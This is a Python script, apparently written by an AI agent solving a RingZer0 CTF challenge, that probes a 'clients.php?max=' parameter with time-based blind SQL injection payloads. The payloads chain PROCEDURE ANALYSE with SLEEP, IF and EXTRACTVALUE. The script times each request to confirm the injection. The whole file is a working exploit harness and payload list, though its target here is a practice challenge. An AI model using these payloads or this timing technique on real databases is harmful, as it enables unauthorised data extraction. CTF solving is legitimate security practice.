#!/usr/bin/env python3
import statistics
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="

PAYLOADS = [
    "1",
    "1 PROCEDURE ANALYSE(1,1)",
    "1 PROCEDURE ANALYSE(SLEEP(2),1)",
    "1 PROCEDURE ANALYSE(IF(1=1,SLEEP(2),0),1)",
    "1 PROCEDURE ANALYSE(IF(1=2,SLEEP(2),0),1)",
    "1 PROCEDURE ANALYSE((SELECT IF(1=1,SLEEP(2),0)),1)",
    "1 PROCEDURE ANALYSE((SELECT IF(1=2,SLEEP(2),0)),1)",
    "1 PROCEDURE ANALYSE(EXTRACTVALUE(1,IF(1=1,SLEEP(2),0)),1)",
]


def fetch(session, payload):
    start = time.time()
    r = session.get(BASE + quote(payload, safe=""), timeout=10)
    return time.time() - start, r.status_code, len(r.content)


def main():
    s = requests.Session()
    s.headers["User-Agent"] = "codex-ctf-timing"
    for payload in PAYLOADS:
        times = []
        statuses = []
        lengths = []
        for _ in range(3):
            elapsed, status, length = fetch(s, payload)
            times.append(elapsed)
            statuses.append(status)
            lengths.append(length)
        print(f"{payload!r}: med={statistics.median(times):.3f}s all={[round(t,3) for t in times]} status={statuses} len={lengths}")


if __name__ == "__main__":
    main()
